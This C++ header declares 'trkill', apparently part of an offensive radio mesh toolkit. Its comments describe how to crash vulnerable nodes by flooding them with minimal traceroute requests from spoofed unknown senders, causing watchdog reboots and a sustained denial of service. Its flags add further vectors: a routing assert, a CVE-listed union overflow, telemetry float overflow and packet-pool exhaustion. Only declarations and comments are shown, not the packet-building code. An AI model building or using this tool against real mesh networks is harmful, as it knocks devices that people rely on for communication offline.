#pragma once
//
// trkill — the traceroute crash. Repeatedly TX the minimal traceroute request
// (Data{portnum=70 TRACEROUTE_APP, want_response=true}, EMPTY RouteDiscovery, no
// bitfield) from an unknown source id at a chosen victim. On vulnerable nodes
// (confirmed on ESP32-C6, e.g. Heltec CT62) the reply-to-unknown-source path
// wedges the CPU -> interrupt watchdog (TG0_WDT) reboot; repeating holds the
// node down as a sustained DoS. See memory/project_traceroute_c6_dos.md.
//
// Same shape as Node Blast: applyCmd() (loop task) arms it, tick() paces the
// packets. Driven from the web tab and the on-screen UI.

#include "tool.h"

namespace hm {

class TraceCrash : public Tool {
 public:
  const char *name() const override { return "trkill"; }
  void begin(PacketBus &bus, Api &api) override;
  void tick() override;
  void applyCmd(const uint8_t *data, size_t len);  // runs on the loop task
  bool running() const { return active_; }

 private:
  void fireOne(uint32_t from);
  void fireRouting(uint32_t from);
  void fireUnionOverflow(uint32_t from);
  void fireTelemetryFloat(uint32_t from);
  void firePoolExhaust(uint32_t from);

  PacketBus *bus_ = nullptr;
  bool active_ = false;
  uint32_t target_ = 0;
  uint32_t baseFrom_ = 0;
  bool randomFrom_ = true;  // from==0 => fresh random unknown id per packet
  bool vecT_ = true;        // traceroute vector (classic; both unset => this one)
  bool vecR_ = false;       // routing want_response assert (GHSA-4q84, old fw)
  bool vecU_ = false;       // union overflow (CVE-2025-24797, fw < 2.6.2)
  bool vecTel_ = false;     // telemetry FLT_MAX render overflow (nRF52/RP2040/STM32)
  bool vecPool_ = false;    // packet-pool exhaustion flood (static-pool targets)
  int telSub_ = 0;          // cycles telemetry variants (env/air/power/health)
  int poolSub_ = 0;         // pin vs trigger alternation for pool exhaustion
  int cur_ = 0;             // round-robin over enabled vectors
  uint8_t channel_ = 0x08;
  uint8_t key_[32];
  size_t keyLen_ = 0;
  int count_ = 0;      // 0 = continuous
  int interval_ = 500;
  uint32_t last_ = 0;
};

bool traceCrashRunning();

}  // namespace hm
